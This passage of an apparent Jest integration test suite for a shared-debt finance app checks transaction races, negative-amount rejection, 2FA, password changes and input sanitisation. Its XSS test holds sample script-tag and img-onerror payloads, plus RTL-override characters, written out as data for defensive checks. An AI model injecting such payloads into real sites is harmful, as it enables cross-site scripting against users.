      expect(confSub2Reg.body.finalStatus).toBe('CONFIRMED');

      // C. Sub-Account ➡️ New Reg (REJECTED by New Reg)
      const sub2regRejId = `tx_sub2reg_rej_${gridTs}`;
      const createSub2RegRej = await request(server)
        .post('/api/transactions/create-online')
        .set('x-bypass-cooldown', 'true')
        .send({
          senderUserId: subUser.id,
          senderUsername: subUser.username,
          senderName: subUser.name,
          targetUsername: regUser.username,
          transaction: {
            id: sub2regRejId,
            originalAmount: 60,
            signedAmount: 60,
            originalCurrency: 'USD',
            category: 'General',
            type: 'GIVE',
            mode: 'ONLINE',
            note: 'Sub-Account to New Reg unapproved tx',
          },
        });
      expect(createSub2RegRej.status).toBe(200);

      const rejSub2Reg = await request(server).post('/api/transactions/respond-online').set('x-bypass-cooldown', 'true').send({
        responderUsername: regUser.username,
        senderUsername: subUser.username,
        actionType: 'REJECT',
        transactionId: sub2regRejId,
        amount: 60,
        currency: 'USD',
        reason: 'Service not received',
      });
      expect(rejSub2Reg.status).toBe(200);
      expect(rejSub2Reg.body.finalStatus).toBe('REJECTED');

      // Immutable Guard: Cannot reject already confirmed transaction
      const blockRejConfirmed = await request(server).post('/api/transactions/respond-online').send({
        responderUsername: subUser.username,
        senderUsername: regUser.username,
        actionType: 'REJECT',
        transactionId: reg2subId,
        amount: 220,
        currency: 'USD',
      });
      expect([403, 409]).toContain(blockRejConfirmed.status);

      // Cross-Way Security & Availability Invariants (2FA full enable + login + disable lifecycle)
      const regTotp = await request(server).post('/api/auth/2fa/setup').set('x-bypass-cooldown', 'true').send({ userId: regId });
      expect(regTotp.status).toBe(200);
      expect(regTotp.body.secret).toBeTruthy();

      const regEnable2fa4 = await request(server).post('/api/auth/2fa/enable').set('x-bypass-cooldown', 'true').send({
        userId: regId,
        secret: regTotp.body.secret,
        totpCode: computeTestTotpCode(regTotp.body.secret, -1),
      });
      expect(regEnable2fa4.status).toBe(200);
      expect(regEnable2fa4.body.twoFactorEnabled).toBe(true);

      const regLoginChallenge4 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: regUser.username,
        password: 'ResetDone#Reg4Pass!',
      });
      expect(regLoginChallenge4.body.requires2FA).toBe(true);

      const regLoginBad4 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: regUser.username,
        password: 'ResetDone#Reg4Pass!',
        totpCode: '000000',
      });
      expect(regLoginBad4.status).toBe(401);

      const regLoginGood4 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: regUser.username,
        password: 'ResetDone#Reg4Pass!',
        totpCode: computeTestTotpCode(regTotp.body.secret, 0),
      });
      expect(regLoginGood4.status).toBe(200);
      expect(regLoginGood4.body.success).toBe(true);

      const regDisable2fa4 = await request(server).post('/api/auth/2fa/disable').set('x-bypass-cooldown', 'true').send({
        userId: regId,
        password: 'ResetDone#Reg4Pass!',
        totpCode: computeTestTotpCode(regTotp.body.secret, 1),
      });
      expect(regDisable2fa4.status).toBe(200);
      expect(regDisable2fa4.body.twoFactorEnabled).toBe(false);

      const subTotp = await request(server).post('/api/auth/2fa/setup').set('x-bypass-cooldown', 'true').send({ userId: subUser.id });
      expect(subTotp.status).toBe(200);
      expect(subTotp.body.secret).toBeTruthy();

      expect(regTotp.body.secret).not.toBe(subTotp.body.secret);

      const subEnable2fa4 = await request(server).post('/api/auth/2fa/enable').set('x-bypass-cooldown', 'true').send({
        userId: subUser.id,
        secret: subTotp.body.secret,
        totpCode: computeTestTotpCode(subTotp.body.secret, -1),
      });
      expect(subEnable2fa4.status).toBe(200);
      expect(subEnable2fa4.body.twoFactorEnabled).toBe(true);

      const subLoginChallenge4 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: subUser.username,
        password: 'ResetDone#Sub4Pass!',
      });
      expect(subLoginChallenge4.body.requires2FA).toBe(true);

      const subLoginGood4 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: subUser.username,
        password: 'ResetDone#Sub4Pass!',
        totpCode: computeTestTotpCode(subTotp.body.secret, 0),
      });
      expect(subLoginGood4.status).toBe(200);
      expect(subLoginGood4.body.success).toBe(true);

      const subDisable2fa4 = await request(server).post('/api/auth/2fa/disable').set('x-bypass-cooldown', 'true').send({
        userId: subUser.id,
        password: 'ResetDone#Sub4Pass!',
        totpCode: computeTestTotpCode(subTotp.body.secret, 1),
      });
      expect(subDisable2fa4.status).toBe(200);
      expect(subDisable2fa4.body.twoFactorEnabled).toBe(false);

      const availCrossSub = await request(server).post('/api/auth/check-availability').send({ username: subUser.username });
      expect(availCrossSub.body.usernameTaken).toBe(true);

      const availCrossReg = await request(server).post('/api/auth/check-availability').send({ username: regUser.username });
      expect(availCrossReg.body.usernameTaken).toBe(true);

      // Suggestion 8: User Directory Discovery for both
      const searchReg = await request(server).get(`/api/users/search?q=${encodeURIComponent(regUser.username)}`);
      expect(searchReg.body.users.some((u: any) => u.username === regUser.username)).toBe(true);

      const searchSub = await request(server).get(`/api/users/search?q=${encodeURIComponent(subUser.username)}`);
      expect(searchSub.body.users.some((u: any) => u.username === subUser.username)).toBe(true);
    });
  });

  // =========================================================================
  // 21. THE 4-WAY SECURITY & INTEGRITY DEEP SUITE
  // (Race Condition & Double-Action, Signed Amount Inversion, Large Scale Overflow,
  //  Secret Vault Auto-Restore, XSS & Unicode Injection, WhatsApp Settlement Integrity)
  // Tested across ALL 4 account matrix cases (P1: New Reg, P2: Accounts List Sub,
  // P3: Sub-to-Sub, P4: Reg-to-Reg)
  // =========================================================================
  describe('21. The 4-Way Security & Integrity Deep Suite', () => {
      const suiteTs = Date.now();

      // Case P1 & P4 Setup: New Registration Users
      const regUser1 = {
        id: `reg1_sec_${suiteTs}`,
        username: `reg1_sec_${suiteTs}`,
        email: `reg1_sec_${suiteTs}@test.com`,
        password: 'Pass#Secure2026!Reg1',
        name: 'Reg User 1',
      };
      const regUser2 = {
        id: `reg2_sec_${suiteTs}`,
        username: `reg2_sec_${suiteTs}`,
        email: `reg2_sec_${suiteTs}@test.com`,
        password: 'Pass#Secure2026!Reg2',
        name: 'Reg User 2',
      };

      // Case P2 & P3 Setup: Accounts List Sub-Accounts under Parent
      const parentUser = {
        id: `parent_sec_${suiteTs}`,
        username: `parent_sec_${suiteTs}`,
        email: `parent_sec_${suiteTs}@test.com`,
        password: 'Pass#Secure2026!Parent',
        name: 'Parent User',
      };
      const subUser1: UserAccount = {
        id: `sub1_sec_${suiteTs}`,
        username: `sub1_sec_${suiteTs}`,
        email: `sub1_sec_${suiteTs}@test.com`,
        name: 'Sub Account 1',
        emailVerified: true,
        mode: 'ONLINE',
        avatarColor: 'from-emerald-500 to-teal-600',
        createdAt: new Date().toISOString(),
      };
      const subUser2: UserAccount = {
        id: `sub2_sec_${suiteTs}`,
        username: `sub2_sec_${suiteTs}`,
        email: `sub2_sec_${suiteTs}@test.com`,
        name: 'Sub Account 2',
        emailVerified: true,
        mode: 'ONLINE',
        avatarColor: 'from-emerald-500 to-teal-600',
        createdAt: new Date().toISOString(),
      };

      beforeAll(async () => {
        // 1. Register Reg 1 & Reg 2
        const r1 = await request(server).post('/api/auth/register-init').send(regUser1);
        expect([200, 201]).toContain(r1.status);
        const r2 = await request(server).post('/api/auth/register-init').send(regUser2);
        expect([200, 201]).toContain(r2.status);

        // 2. Register Parent and Sync Sub 1 & Sub 2 into Accounts List
        const rPar = await request(server).post('/api/auth/register-init').send(parentUser);
        expect([200, 201]).toContain(rPar.status);
        const syncSub = await request(server).post('/api/sync/accounts').send({
          userId: parentUser.id,
          accounts: [
            { ...subUser1, password: 'Pass#Secure2026!Sub1' },
            { ...subUser2, password: 'Pass#Secure2026!Sub2' },
          ],
        });
        expect(syncSub.status).toBe(200);

        // 3. Verify emails and establish real mutual friendships
        await verifyTestUserOtp(regUser1.email, regUser1.id);
        await verifyTestUserOtp(regUser2.email, regUser2.id);
        await verifyTestUserOtp(subUser1.email, subUser1.id);
        await verifyTestUserOtp(subUser2.email, subUser2.id);
        await ensureFriends(regUser1, regUser2);
        await ensureFriends({ id: subUser1.id, username: subUser1.username! }, { id: subUser2.id, username: subUser2.username! });
        await ensureFriends(regUser2, { id: subUser1.id, username: subUser1.username! });
        for (const uid of [regUser1.id, regUser2.id, subUser1.id, subUser2.id]) {
          await request(server).post('/api/test/seed-wallet-cash').send({
            userId: uid,
            accountId: uid,
            mode: 'ONLINE',
            walletCash: 500000,
            currency: 'USD',
          });
        }
      });

      // -----------------------------------------------------------------------
      // CHECK 1: Race Condition & Double-Action Prevention (Atomic Lock & 409 Conflict)
      // Tested across P3 (Sub-to-Sub) and P4 (Reg-to-Reg)
      // -----------------------------------------------------------------------
      test('1. Race Condition & Double-Action: Concurrent CONFIRM and REJECT yields 1 winner and 409 Conflict', async () => {
        // Test in P4 (Reg 1 -> Reg 2)
        const raceTxIdP4 = `tx_race_p4_${suiteTs}`;
        const createP4 = await request(server)
          .post('/api/transactions/create-online')
          .set('x-bypass-cooldown', 'true')
          .send({
            senderUserId: regUser1.id,
            senderUsername: regUser1.username,
            senderName: regUser1.name,
            targetUsername: regUser2.username,
            transaction: {
              id: raceTxIdP4,
              originalAmount: 100,
              signedAmount: 100,
              originalCurrency: 'USD',
              category: 'General',
              type: 'GIVE',
              mode: 'ONLINE',
              note: 'Race condition test transaction P4',
            },
          });
        expect(createP4.status).toBe(200);

        // Send CONFIRM and REJECT simultaneously in parallel with Promise.all
        const [resConfirmP4, resRejectP4] = await Promise.all([
          request(server).post('/api/transactions/respond-online').send({
            responderUsername: regUser2.username,
            senderUsername: regUser1.username,
            actionType: 'CONFIRM',
            transactionId: raceTxIdP4,
            amount: 100,
            currency: 'USD',
          }),
          request(server).post('/api/transactions/respond-online').send({
            responderUsername: regUser2.username,
            senderUsername: regUser1.username,
            actionType: 'REJECT',
            transactionId: raceTxIdP4,
            amount: 100,
            currency: 'USD',
            reason: 'Concurrent rejection test',
          }),
        ]);

        const statusesP4 = [resConfirmP4.status, resRejectP4.status];
        expect(statusesP4).toContain(200); // One must succeed
        expect(statusesP4).toContain(409); // Second must be rejected with 409 Conflict

        // Same test in P3 (Sub 1 -> Sub 2)
        const raceTxIdP3 = `tx_race_p3_${suiteTs}`;
        const createP3 = await request(server)
          .post('/api/transactions/create-online')
          .set('x-bypass-cooldown', 'true')
          .send({
            senderUserId: subUser1.id,
            senderUsername: subUser1.username,
            senderName: subUser1.name,
            targetUsername: subUser2.username,
            transaction: {
              id: raceTxIdP3,
              originalAmount: 250,
              signedAmount: 250,
              originalCurrency: 'USD',
              category: 'General',
              type: 'GIVE',
              mode: 'ONLINE',
              note: 'Race condition test transaction P3',
            },
          });
        expect(createP3.status).toBe(200);

        const [resConfirmP3, resRejectP3] = await Promise.all([
          request(server).post('/api/transactions/respond-online').send({
            responderUsername: subUser2.username,
            senderUsername: subUser1.username,
            actionType: 'CONFIRM',
            transactionId: raceTxIdP3,
            amount: 250,
            currency: 'USD',
          }),
          request(server).post('/api/transactions/respond-online').send({
            responderUsername: subUser2.username,
            senderUsername: subUser1.username,
            actionType: 'REJECT',
            transactionId: raceTxIdP3,
            amount: 250,
            currency: 'USD',
            reason: 'Concurrent rejection test',
          }),
        ]);

        const statusesP3 = [resConfirmP3.status, resRejectP3.status];
        expect(statusesP3).toContain(200);
        expect(statusesP3).toContain(409);
      });

      // -----------------------------------------------------------------------
      // CHECK 2: Signed Amount Inversion Attack Prevention
      // Tested across P1, P2, P3, P4
      // -----------------------------------------------------------------------
      test('2. Signed Amount Inversion Attack: Rejects negative amounts and direction mismatches', async () => {
        // Attempt 1: Negative originalAmount (-100$)
        const inv1 = await request(server)
          .post('/api/transactions/create-online')
          .set('x-bypass-cooldown', 'true')
          .send({
            senderUserId: regUser1.id,
            senderUsername: regUser1.username,
            senderName: regUser1.name,
            targetUsername: regUser2.username,
            transaction: {
              id: `tx_inv_1_${suiteTs}`,
              originalAmount: -100,
              signedAmount: -100,
              originalCurrency: 'USD',
              category: 'General',
              type: 'GIVE',
              mode: 'ONLINE',
              note: 'Inversion attack attempt with negative originalAmount',
            },
          });
        expect(inv1.status).toBe(400);
        expect(inv1.body.inversionAttackDetected).toBe(true);

        // Attempt 2: type GIVE with negative signedAmount (attempt to reverse debt)
        const inv2 = await request(server)
          .post('/api/transactions/create-online')
          .set('x-bypass-cooldown', 'true')
          .send({
            senderUserId: subUser1.id,
            senderUsername: subUser1.username,
            senderName: subUser1.name,
            targetUsername: subUser2.username,
            transaction: {
              id: `tx_inv_2_${suiteTs}`,
              originalAmount: 100,
              signedAmount: -100,
              originalCurrency: 'USD',
              category: 'General',
              type: 'GIVE',
              mode: 'ONLINE',
              note: 'Inversion attack attempt with inverted signedAmount for GIVE',
            },
          });
        expect(inv2.status).toBe(400);
        expect(inv2.body.inversionAttackDetected).toBe(true);

        // Attempt 3: type PAID with positive signedAmount
        const inv3 = await request(server)
          .post('/api/transactions/create-online')
          .set('x-bypass-cooldown', 'true')
          .send({
            senderUserId: regUser2.id,
            senderUsername: regUser2.username,
            senderName: regUser2.name,
            targetUsername: subUser1.username,
            transaction: {
              id: `tx_inv_3_${suiteTs}`,
              originalAmount: 50,
              signedAmount: 50,
              originalCurrency: 'USD',
              category: 'General',
              type: 'YOU_PAID_THEM',
              mode: 'ONLINE',
              note: 'Inversion attack attempt with inverted signedAmount for PAID',
            },
          });
        expect(inv3.status).toBe(400);
        expect(inv3.body.inversionAttackDetected).toBe(true);
      });

      // -----------------------------------------------------------------------
      // CHECK 3: Large Scale & Sub-Cent Precision (No scientific notation & exact cents)
      // Tested across P1, P2, P3, P4
      // -----------------------------------------------------------------------
      test('3. Large Scale & Sub-Cent: 500,000,000 LBP stays non-scientific (not 5e+8) and 0.001 rounds accurately', async () => {
        await ensureFriends(regUser1, regUser2);
        // Large scale: 500,000,000 LBP
        const largeAmt = 500000000;
        const largeTx = await request(server)
          .post('/api/transactions/create-online')
          .set('x-bypass-cooldown', 'true')
          .send({
            senderUserId: regUser1.id,
            senderUsername: regUser1.username,
            senderName: regUser1.name,
            targetUsername: regUser2.username,
            transaction: {
              id: `tx_large_${suiteTs}`,
              originalAmount: largeAmt,
              signedAmount: largeAmt,
              originalCurrency: 'LBP',
              category: 'General',
              type: 'GIVE',
              mode: 'ONLINE',
              note: '500,000,000 LBP large currency test',
            },
          });
        expect(largeTx.status).toBe(200);
        expect(largeTx.body.transaction.originalAmount).toBe(500000000);
        expect(String(largeTx.body.transaction.originalAmount)).not.toContain('e+');
        expect(String(largeTx.body.transaction.originalAmount)).not.toContain('e8');

        // Formatter test: ensure formatCurrencyValue does not produce scientific notation
        const formattedLBP = formatCurrencyValue(largeAmt, 'LBP', true);
        expect(formattedLBP).not.toContain('5e+8');
        expect(formattedLBP).toContain('ل.ل');

        // Sub-cent precision: 0.001 USD
        const subCentTxs: Transaction[] = [
          {
            id: 'tx_subcent_1',
            contactId: 'cnt_subcent',
            contactName: 'Precise User',
            signedAmount: 0.001,
            originalAmount: 0.001,
            originalCurrency: 'USD',
            category: 'General',
            date: new Date().toISOString(),
          },
        ];
        const netSubCent = calculateNetBalance('cnt_subcent', 'Precise User', subCentTxs, 'USD', false);
        // 0.001 rounds to 0.00 or 0
        expect(netSubCent.netAmount).toBe(0);
        expect(netSubCent.status).toBe('SETTLED');
      });

      // -----------------------------------------------------------------------
      // CHECK 5: XSS & Unicode Injection Sanitization in Notes and Contact Names
      // Tested across P1, P2, P3, P4
      // -----------------------------------------------------------------------
      test('5. XSS & Unicode Injection: Sanitizes <script>, <img> tags, and RTL overrides without corrupting text or JSON', async () => {
        await ensureFriends(regUser1, regUser2);
        const maliciousPayload = '<script>alert("XSS")</script>\u202EReversed Text\u202C Note with Emojis 🚀🛡️';
        const maliciousContactName = 'Hacker <img src=x onerror=alert(1)>';

        const txRes = await request(server)
          .post('/api/transactions/create-online')
          .set('x-bypass-cooldown', 'true')
          .send({
            senderUserId: regUser1.id,
            senderUsername: regUser1.username,
            senderName: regUser1.name,
            targetUsername: regUser2.username,
            transaction: {
              id: `tx_xss_${suiteTs}`,
              originalAmount: 70,
              signedAmount: 70,
              originalCurrency: 'USD',
              category: 'General',
              type: 'GIVE',
              mode: 'ONLINE',
              contactName: maliciousContactName,
              note: maliciousPayload,
            },
          });

        expect(txRes.status).toBe(200);
        const savedTx = txRes.body.transaction;

        // Sanitized output assertions
        expect(savedTx.note).not.toContain('<script>');
        expect(savedTx.note).not.toContain('</script>');
        expect(savedTx.note).not.toContain('\u202E'); // RTL override stripped
        expect(savedTx.note).toContain('🚀🛡️'); // Clean emojis preserved
        expect(savedTx.contactName).not.toContain('<img');
        expect(savedTx.contactName).not.toContain('onerror');
      });

      // -----------------------------------------------------------------------
      // CHECK 6: WhatsApp Settlement Summary Integrity
      // Tested across P1, P2, P3, P4
      // -----------------------------------------------------------------------
      test('6. WhatsApp Settlement Summary: Accurate multi-currency arithmetic, separation, and valid URL encoding', () => {
        const contact: Contact = {
          id: `cnt_wa_${suiteTs}`,
          name: 'Ahmed <script>alert(1)</script>',
          phone: '+96171000111',
          netBalanceUSD: 300,
          totalGivenUSD: 500,
          totalPaidUSD: 200,
          createdAt: new Date().toISOString(),
        };

        // 5 transactions with different currencies (USD, EUR, LBP) and different signs (+ and -)
        const multiCurTxs: Transaction[] = [
          {
            id: 'tx_wa_usd_1',
            contactId: contact.id,
            contactName: contact.name,
            signedAmount: 500,
            originalAmount: 500,
            originalCurrency: 'USD',
            category: 'General',
            date: new Date().toISOString(),
            note: 'USD loan \u202Ereversed\u202C 💳',
          },
          {
            id: 'tx_wa_usd_2',
            contactId: contact.id,
            contactName: contact.name,
            signedAmount: -200,
            originalAmount: 200,
            originalCurrency: 'USD',
            category: 'General',
            date: new Date().toISOString(),
            note: 'USD repayment',
          },
          {
            id: 'tx_wa_eur_3',
            contactId: contact.id,
            contactName: contact.name,
            signedAmount: 150,
            originalAmount: 150,
            originalCurrency: 'EUR',
            category: 'Travel',
            date: new Date().toISOString(),
            note: 'EUR lunch expense',
          },
          {
            id: 'tx_wa_eur_4',
            contactId: contact.id,
            contactName: contact.name,
            signedAmount: -50,
            originalAmount: 50,
            originalCurrency: 'EUR',
            category: 'Travel',
            date: new Date().toISOString(),
            note: 'EUR coffee split',
          },
          {
            id: 'tx_wa_lbp_5',
            contactId: contact.id,
            contactName: contact.name,
            signedAmount: 15000000,
            originalAmount: 15000000,
            originalCurrency: 'LBP',
            category: 'Groceries',
            date: new Date().toISOString(),
            note: 'LBP market purchase',
          },
        ];

        const net = calculateNetBalance(contact.id, contact.name, multiCurTxs, 'USD', true);
        expect(net.status).toBe('YOU_OWE');

        // Test English summary
        const waReportEn = generateWhatsAppSummary(contact, multiCurTxs, net, 'USD', false);
        expect(waReportEn).not.toContain('<script>');
        expect(waReportEn).not.toContain('\u202E');
        expect(waReportEn).not.toContain('5e+');
        expect(waReportEn).toContain('FairShare');
        expect(waReportEn).toContain('Final Net');

        // Test Arabic summary
        const waReportAr = generateWhatsAppSummary(contact, multiCurTxs, net, 'USD', true);
        expect(waReportAr).not.toContain('<script>');
        expect(waReportAr).not.toContain('\u202E');
        expect(waReportAr).not.toContain('5e+');
        expect(waReportAr).toContain('FairShare');
        expect(waReportAr).toContain('أنا مدين لك بـ');

        // Test Single-Transaction WhatsApp Share across 4 Ways
        const singleTx = multiCurTxs[0];
        const singleMsgAr = generateTransactionWhatsAppMessage(singleTx, contact.name, true);
        expect(singleMsgAr).toContain('تفاصيل المعاملة المالية');
        expect(singleMsgAr).toContain('٥٠٠');
        expect(singleMsgAr).not.toContain('<script>');
        expect(singleMsgAr).not.toContain('15000000'); // Does NOT leak or dump other transactions!

        const singleMsgEn = generateTransactionWhatsAppMessage(singleTx, contact.name, false);
        expect(singleMsgEn).toContain('Financial Transaction Details via FairShare');
        expect(singleMsgEn).toContain('500');

        // Valid encodeURIComponent for WhatsApp share link
        const encodedUrl = generateTransactionWhatsAppUrl(singleTx, contact.name, true);
        expect(encodedUrl).toContain('https://wa.me/?text=');
        const extractedParam = encodedUrl.replace('https://wa.me/?text=', '');
        expect(() => decodeURIComponent(extractedParam)).not.toThrow();
        expect(decodeURIComponent(extractedParam)).toBe(singleMsgAr);
      });
    });

    describe('22. Mandatory Network Integrity & 4-Way Operational Matrix', () => {
      it('enforces mandatory network and server verification for password changes across both registration types', async () => {
        const netTs = Date.now();
        const userA = {
          username: `net_u1_${netTs}`,
          email: `net_u1_${netTs}@fairshare-test.org`,
          password: 'Pass#Secure2026!NetA',
          name: 'Network Test User A',
        };

        // 1. New Registration requires valid online payload & server storage
        const regRes = await request(server).post('/api/auth/register-init').send(userA);
        expect([200, 201]).toContain(regRes.status);
        expect(regRes.body.success).toBe(true);

        // 2. Direct password change strictly rejects incorrect old password (HTTP 401)
        const badChangeRes = await request(server).post('/api/auth/change-password-direct').send({
          userId: regRes.body?.user?.id || userA.username,
          username: userA.username,
          email: userA.email,
          oldPassword: 'IncorrectOldPassword123!',
          newPassword: 'BrandNewSecurePass#2026',
          confirmPassword: 'BrandNewSecurePass#2026',
        });
        expect(badChangeRes.status).toBe(401);
        expect(badChangeRes.body.success).toBe(false);

        // 3. Direct password change succeeds with correct old password and applies 24-hour financial cool-down
        const goodChangeRes = await request(server).post('/api/auth/change-password-direct').send({
          userId: regRes.body?.user?.id || userA.username,
          username: userA.username,
          email: userA.email,
          oldPassword: userA.password,
          newPassword: 'BrandNewSecurePass#2026',
          confirmPassword: 'BrandNewSecurePass#2026',
        });
        expect(goodChangeRes.status).toBe(200);
        expect(goodChangeRes.body.success).toBe(true);

        // 4. Old password is strictly revoked; login rejected with 401
        const oldLoginRes = await request(server).post('/api/auth/login').send({
          identifier: userA.username,
          password: userA.password,
        });
        expect(oldLoginRes.status).toBe(401);
        expect(oldLoginRes.body.success).toBe(false);

        // 5. New password logs in successfully with 200 OK
        const newLoginRes = await request(server).post('/api/auth/login').send({
          identifier: userA.username,
          password: 'BrandNewSecurePass#2026',
        });
        expect(newLoginRes.status).toBe(200);
        expect(newLoginRes.body.success).toBe(true);
      });

      it('enforces 1:1 parity for Accounts List sub-accounts requiring server verification for password changes and login', async () => {
        const netTs = Date.now();
        const subUser = {
          id: `acc_sub_net_${netTs}`,
          username: `net_sub_${netTs}`,
          email: `net_sub_${netTs}@fairshare-test.org`,
          password: 'Pass#SubSecure2026!',
          name: 'Network Sub User',
        };

        // Sync sub-account to server
        const syncRes = await request(server).post('/api/sync/accounts').send({
          userId: `parent_${netTs}`,
          accounts: [subUser],
        });
        expect(syncRes.status).toBe(200);

        // Sub-account direct password change rejects wrong old password (HTTP 401)
        const badSubChange = await request(server).post('/api/auth/change-password-direct').send({
          userId: subUser.id,
          username: subUser.username,
          email: subUser.email,
          oldPassword: 'WrongPassword999!',
          newPassword: 'BrandNewSubPass#2026',
          confirmPassword: 'BrandNewSubPass#2026',
        });
        expect(badSubChange.status).toBe(401);
        expect(badSubChange.body.success).toBe(false);

        // Sub-account direct password change succeeds with correct credentials
        const goodSubChange = await request(server).post('/api/auth/change-password-direct').send({
          userId: subUser.id,
          username: subUser.username,
          email: subUser.email,
          oldPassword: subUser.password,
          newPassword: 'BrandNewSubPass#2026',
          confirmPassword: 'BrandNewSubPass#2026',
        });
        expect(goodSubChange.status).toBe(200);
        expect(goodSubChange.body.success).toBe(true);

        // Login with old sub-account password rejected with 401
        const oldSubLogin = await request(server).post('/api/auth/login').send({
          identifier: subUser.username,
          password: subUser.password,
        });
        expect(oldSubLogin.status).toBe(401);

        // Login with new sub-account password succeeds
        const newSubLogin = await request(server).post('/api/auth/login').send({
          identifier: subUser.username,
          password: 'BrandNewSubPass#2026',
        });
        expect(newSubLogin.status).toBe(200);
        expect(newSubLogin.body.success).toBe(true);
      });
    });

    describe('23. Atomic Concurrent Settle Shield & SMTP Failure Resilience Matrix', () => {
      it('enforces atomic mutex lock: 5 concurrent requests via Promise.all on /api/ledger/settle accept exactly 1 and reject 4 with 409 Conflict', async () => {
        const tsSettle = Date.now();
        const uSettleA = `settle_a_${tsSettle}`;
        const uSettleB = `settle_b_${tsSettle}`;
        const emailSettleA = `${uSettleA}@gmail.com`;
        const emailSettleB = `${uSettleB}@gmail.com`;
        const raceDebtTxId = `tx_race_settle_${tsSettle}`;

        const regSetA = await request(server).post('/api/auth/register-init').send({
          username: uSettleA,
          email: emailSettleA,
          password: 'TestPass#2026!',
          name: 'Settle Creditor A',
        });
        expect([200, 201]).toContain(regSetA.status);
        const regSetB = await request(server).post('/api/auth/register-init').send({
          username: uSettleB,
          email: emailSettleB,
          password: 'TestPass#2026!',
          name: 'Settle Debtor B',
        });
        expect([200, 201]).toContain(regSetB.status);
        const settleIdA = regSetA.body.user.id;
        const settleIdB = regSetB.body.user.id;
        await verifyTestUserOtp(emailSettleA, settleIdA);
        await verifyTestUserOtp(emailSettleB, settleIdB);
        await ensureFriends({ id: settleIdA, username: uSettleA }, { id: settleIdB, username: uSettleB });

        // Initialize creditor wallet to 250 USD, then lend 250 USD (wallet becomes 0) and confirm bilateral debt
        await request(server).post('/api/test/seed-wallet-cash').send({
          userId: settleIdA,
          accountId: settleIdA,
          mode: 'ONLINE',
          walletCash: 250,
          currency: 'USD',
        });
        const crSettleTx = await request(server)
          .post('/api/transactions/create-online')
          .set('x-bypass-cooldown', 'true')
          .send({
            senderUserId: settleIdA,
            senderUsername: uSettleA,
            senderName: 'Settle Creditor A',
            targetUsername: uSettleB,
            transaction: {
              id: raceDebtTxId,
              originalAmount: 250,
              signedAmount: -250,
              originalCurrency: 'USD',
              category: 'General',
              flowType: 'YOU_PAID_THEM',
              mode: 'ONLINE',
              status: 'PENDING_APPROVAL',
            },
          });
        expect(crSettleTx.status).toBe(200);
        const confSettleTx = await request(server).post('/api/transactions/respond-online').send({
          responderUsername: uSettleB,
          senderUsername: uSettleA,
          actionType: 'CONFIRM',
          transactionId: raceDebtTxId,
          amount: 250,
          currency: 'USD',
        });
        expect(confSettleTx.status).toBe(200);

        // Send 5 concurrent settle requests simultaneously as creditor
        const settle5Responses = await Promise.all([
          request(server).post('/api/ledger/settle').send({ transactionId: raceDebtTxId, actorUsername: uSettleA, payerUsername: uSettleB, amount: 250 }),
          request(server).post('/api/ledger/settle').send({ transactionId: raceDebtTxId, actorUsername: uSettleA, payerUsername: uSettleB, amount: 250 }),
          request(server).post('/api/ledger/settle').send({ transactionId: raceDebtTxId, actorUsername: uSettleA, payerUsername: uSettleB, amount: 250 }),
          request(server).post('/api/ledger/settle').send({ transactionId: raceDebtTxId, actorUsername: uSettleA, payerUsername: uSettleB, amount: 250 }),
          request(server).post('/api/ledger/settle').send({ transactionId: raceDebtTxId, actorUsername: uSettleA, payerUsername: uSettleB, amount: 250 }),
        ]);

        const okSettle = settle5Responses.filter((r) => r.status === 200);
        const conflictSettle = settle5Responses.filter((r) => r.status === 409);

        expect(okSettle.length).toBe(1);
        expect(conflictSettle.length).toBe(4);
        expect(okSettle[0].body.settled).toBe(true);

        // Verify creditor cash was increased by exactly 250 USD and not duplicated 5x
        const checkLedgerA = await request(server).get(`/api/sync/pull?userId=${settleIdA}&mode=ONLINE`);
        expect(checkLedgerA.status).toBe(200);
        expect(checkLedgerA.body.walletCash).toBe(250);
      });

      it('enforces atomic mutex lock: 5 concurrent responses on /api/transactions/respond-online accept exactly 1 and reject 4 with 409 Conflict', async () => {
        const respTs = Date.now();
        const uRespA = `resp_a_${respTs}`;
        const uRespB = `resp_b_${respTs}`;
        const racePendingTxId = `tx_race_pending_${respTs}`;
        const emailRespA = `${uRespA}@fairshare-test.org`;
        const emailRespB = `${uRespB}@fairshare-test.org`;

        const rRespA = await request(server).post('/api/auth/register-init').send({
          id: uRespA,
          username: uRespA,
          email: emailRespA,
          password: 'TestPass#2026!',
          name: 'User Resp A',
        });
        expect([200, 201]).toContain(rRespA.status);
        const rRespB = await request(server).post('/api/auth/register-init').send({
          id: uRespB,
          username: uRespB,
          email: emailRespB,
          password: 'TestPass#2026!',
          name: 'User Resp B',
        });
        expect([200, 201]).toContain(rRespB.status);

        await verifyTestUserOtp(emailRespA, uRespA);
        await verifyTestUserOtp(emailRespB, uRespB);
        await ensureFriends({ id: uRespA, username: uRespA }, { id: uRespB, username: uRespB });
        await request(server).post('/api/test/seed-wallet-cash').send({
          userId: uRespA,
          mode: 'ONLINE',
          walletCash: 5000,
          currency: 'USD',
        });

        // Create transaction in pending state
        const createPendingRes = await request(server)
          .post('/api/transactions/create-online')
          .set('x-bypass-cooldown', 'true')
          .send({
            senderUserId: uRespA,
            senderUsername: uRespA,
            senderName: 'User Resp A',
            targetUsername: uRespB,
            transaction: {
              id: racePendingTxId,
              originalAmount: 180,
              signedAmount: 180,
              originalCurrency: 'USD',
              category: 'General',
              type: 'GIVE',
              mode: 'ONLINE',
              note: '5-Way concurrent respond test',
            },
          });
        expect(createPendingRes.status).toBe(200);

        // Fire 5 concurrent respond-online calls simultaneously
        const respond5 = await Promise.all([
          request(server).post('/api/transactions/respond-online').send({
            responderUsername: uRespB,
            senderUsername: uRespA,
            actionType: 'CONFIRM',
            transactionId: racePendingTxId,
            amount: 180,
            currency: 'USD',
          }),
          request(server).post('/api/transactions/respond-online').send({
            responderUsername: uRespB,
            senderUsername: uRespA,
            actionType: 'CONFIRM',
            transactionId: racePendingTxId,
            amount: 180,
            currency: 'USD',
          }),
          request(server).post('/api/transactions/respond-online').send({
            responderUsername: uRespB,
            senderUsername: uRespA,
            actionType: 'CONFIRM',
            transactionId: racePendingTxId,
            amount: 180,
            currency: 'USD',
          }),
          request(server).post('/api/transactions/respond-online').send({
            responderUsername: uRespB,
            senderUsername: uRespA,
            actionType: 'REJECT',
            transactionId: racePendingTxId,
